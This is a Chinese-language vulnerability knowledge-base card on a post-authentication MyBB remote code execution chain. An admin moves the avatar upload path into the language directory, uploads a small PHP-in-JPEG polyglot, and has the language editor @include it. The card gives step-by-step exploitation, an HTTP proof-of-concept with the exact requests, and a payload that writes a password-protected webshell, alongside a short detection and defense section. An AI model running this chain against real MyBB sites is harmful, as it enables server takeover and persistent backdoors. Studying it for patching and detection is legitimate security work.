---
id: web-php-file-inclusion-mybb-avatar-uploadpath-language-include-rce
title: MyBB 后台把头像上传路径改到语言目录：上传小图片马后经语言文件编辑 @include 执行
type: scenario
domain: web
path: web/php/file-inclusion
technique: mybb-avatar-uploadpath-language-edit-include-image-rce
tags:
- php
- mybb
- file-inclusion
- image-upload
- polyglot
- settings
- admin
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1217
  verified_at: '2026-12-14T05:42:13+08:00'
  notes: 已对照原文与23张图核对：languages.php edit分支basename(lang/file)+folder拼接+POST @include、functions_upload.php的../前缀avataruploadpath、settings.php upsetting更新与://拦截、后台把Avatar Upload Path改为./inc/languages/english、上传phpinfo.jpg、Burp改file=avatar_1.jpg后include执行phpinfo(PHP 7.0.12/Windows)、muma.jpg写/mybb/admin/shell.php均一致；原文未标注MyBB具体版本，未设affected_versions；验证者未复现
url: /docs/web/php/file-inclusion/web-php-file-inclusion-mybb-avatar-uploadpath-language-include-rce/
draft: false
kb_aliases:
- MyBB 后台 getshell
- avataruploadpath 修改
- 语言文件 include 图片马
- inc/languages 图片包含
- 头像上传目录改到语言目录
- MyBB 图片马 RCE
---

## 一句话结论

MyBB 后台语言文件编辑器在 POST 时执行 `@include $editfile`，而 `$editfile = MYBB_ROOT."inc/languages/".basename(lang)."/".basename(file)`——`basename()` 堵住了路径穿越，但后台「设置」接口可以修改 `avataruploadpath`（只拦截含 `: //` 的值），把它改成 `./inc/languages/english` 后上传一个小于 1KB 的图片马（落地为 `avatar_1.jpg`），再在语言编辑 POST 里把 `file` 改成该文件名，`@include` 就会按内容解析图片里的 `<?php ?>` 标签并执行，后台权限升级为代码执行。

## 原理

- **include sink**：`admin/modules/config/languages.php` 的 `edit` 分支中，`$editlang = basename($mybb->input['lang']);`、`$folder = MYBB_ROOT."inc/languages/".$editlang."/";`；若 `isset($mybb->input['file'])`，则 `$file = basename($mybb->input['file']);`（`inadmin==1` 时前缀 `admin/`），`$editfile = $folder.$file;`；POST 请求时无条件 `@include $editfile;` 用于读取语言键值。`basename()` 使 `lang`/`file` 都不能穿越目录，包含目标被限制在 `inc/languages/<lang>/` 内。
- **上传路径可改**：头像上传在 `inc/functions_upload.php` 中使用 `$mybb->settings['avataruploadpath']` 作为落地目录（管理员上下文前缀 `../`），文件名固定为 `avatar_<uid>.<ext>`。后台 `admin/modules/config/settings.php` 的 `action=change` 分支把 POST `upsetting` 数组按字段名更新进 settings 表：`$fields=array('uploadspath','cdnpath','avataruploadpath')` 只检查值中不含 `': //'`（防止指向远程），随后 `$db->update_query("settings", array('value'=>...), "name='...'")`，没有目录白名单。因此可把 `avataruploadpath` 设为 `./inc/languages/english`。
- **两步组合**：上传目录被移动到语言目录后，头像文件（`avatar_1.jpg`）就落在 `inc/languages/english/` 下；语言编辑器的 `file` 参数用 `basename()` 取文件名，正好能指向这个文件。两个“单独看都合理”的功能（可配置上传路径 + 按文件名包含语言文件）叠加，形成“上传即被包含”。
- **为什么图片能执行**：PHP `include` 按文件内容查找 `<?php ?>` 标签，不看扩展名和 Content-Type；图片马中的 PHP 代码随 include 执行（原文以 `phpinfo()` 与一句话验证）。
- **小于 1KB 的原因**：头像上传可能触发图片缩放/重新编码，较大的图片会把末尾的 PHP 代码压掉或重写，因此木马图片要足够小（原文经验值 <1KB）以躲过重编码。
- **包含后文件损坏**：原文指出包含后图片文件会被破坏，所以实用 payload 不只是回显，而是借一次执行写入独立 shell 文件（原文 muma.jpg 在 `/mybb/admin` 生成 `shell.php`，密码 `a`），随后直接访问 shell。

## 触发条件

- 攻击者拥有 MyBB 后台管理员会话（该漏洞仅后台利用）。
- MyBB 存在 `config-languages` 编辑模块与 `config-settings` 修改模块，`inc/languages/<lang>.php` 存在（原文 `english`）。
- Web 进程对 `inc/languages/english/` 可写（头像上传目录指向此处后可写入）。
- 头像上传功能开启，且上传的图片马足够小（<1KB）不会被重编码破坏。
- 语言编辑 POST 能带上正确的 `my_post_key` 等表单字段（从页面获取）。

## 利用步骤

1. 登录后台，访问 `admin/index.php?module=config-settings&action=change`，在 `Avatar Upload Path` 处把值改为 `./inc/languages/english` 并保存（值中不能含 `: //`）。
2. 访问 `admin/index.php?module=user-users&action=edit&uid=1#tab_avatar`，勾选移除当前头像，上传小于 1KB 的图片马（如 `phpinfo.jpg`：合法 JPEG 头 + `<?php phpinfo();?>` 或写入 shell 的代码），保存用户。
3. 确认文件落地为 `inc/languages/english/avatar_1.jpg`（可从页面头像链接或直接访问确认）。
4. 访问 `admin/index.php?module=config-languages&action=edit&lang=english`，随便点一个语言文件编辑，抓包（POST 带 `my_post_key`、`lang=english`、`editwith`、`update` 等字段）。
5. 把请求体中的 `file` 改为 `avatar_1.jpg`（必要时带 `&a=phpinfo();` 作为 payload 参数）放包，`@include` 执行图片中的 PHP 代码。
6. 若 payload 用于写文件，访问生成的 shell（如 `/mybb/admin/shell.php?a=phpinfo();`）验证；后续用一句话管理。

## PoC

```http
# 1) 修改头像上传路径
POST /mybb/admin/index.php?module=config-settings&action=change HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Cookie: <管理员会话>

my_post_key=<页面 token>&upsetting[avataruploadpath]=./inc/languages/english&upsetting[uploadspath]=./uploads&...（其余设置原样带回）

# 2) 上传小图片马（multipart，phpinfo.jpg < 1KB，JPEG 头 + <?php phpinfo();?>）
POST /mybb/admin/index.php?module=user-users&action=edit&uid=1 HTTP/1.1
Content-Type: multipart/form-data; boundary=...

# 3) 语言编辑 include 图片马
POST /mybb/admin/index.php?module=config-languages&action=edit HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Cookie: <管理员会话>

my_post_key=<页面 token>&file=avatar_1.jpg&lang=english&editwith=&update=...&a=phpinfo();
# 响应体在图片二进制后返回 phpinfo() 页面
```

说明：原文环境为 PHP 7.0.12 / Windows；包含后图片可能损坏，最终 payload 写入 `shell.php` 再访问（`/mybb/admin/shell.php?a=...`）。

## 变体与关联

- 同 sink 不同前置：[[web-php-file-inclusion-cmseasy-language-edit-lang-choice-upload-image-rce]]（CmsEasy 语言编辑用 GET `lang_choice` 直接穿越到上传目录；本卡是 MyBB 用 `basename()` 堵死穿越后，反过来把上传目录改到语言目录）。
- 相邻图片马/上传包含链：[[web-php-rce-eyoucms-backend-image-horse-template-include]]、[[web-php-file-inclusion-language-pref-path-traversal-image-polyglot-rce]]、[[web-php-rce-pbootcms-require-avatar-upload-log-inclusion]]、[[web-php-framework-laravel-admin-cve-2023-24249-avatar-upload-webshell]]。
- 变体：修改其它路径类 setting（`uploadspath`、`cdnpath`）把上传目录挪到任意可包含目录；用日志/临时文件/插件目录作为 include 目标；若头像重编码无法绕过，可换用不重编码的上传点。
- 边界：`basename()` 阻断 `lang`/`file` 穿越；setting 值含 `: //` 被拒（不能用远程 URL）；目标目录不可写、头像上传关闭、图片被强制重编码或 include 被禁用时失效。

## 检测与防御

- 语言文件编辑不应 `include` 用户可写目录中的文件；语言包固定为服务端受控文件，或把 `inc/languages` 移出 Web 可写范围。
- 设置更新接口对路径类 setting 做白名单（只允许固定目录，`realpath` 后前缀校验），禁止把上传目录指向代码/语言/模板目录。
- 上传图片强制重编码并剥离非图片内容；上传目录禁止脚本执行（Nginx `location ~ \.php$` 限制、`php_admin_flag engine off`）。
- 检测：`avataruploadpath`/`uploadspath` 等路径设置被改为 `inc/languages`、模板等敏感目录；语言编辑请求的 `file` 指向图片扩展名；`inc/languages` 下出现 `avatar_*.jpg` 且被 POST 包含；Web 进程在语言目录写入文件。
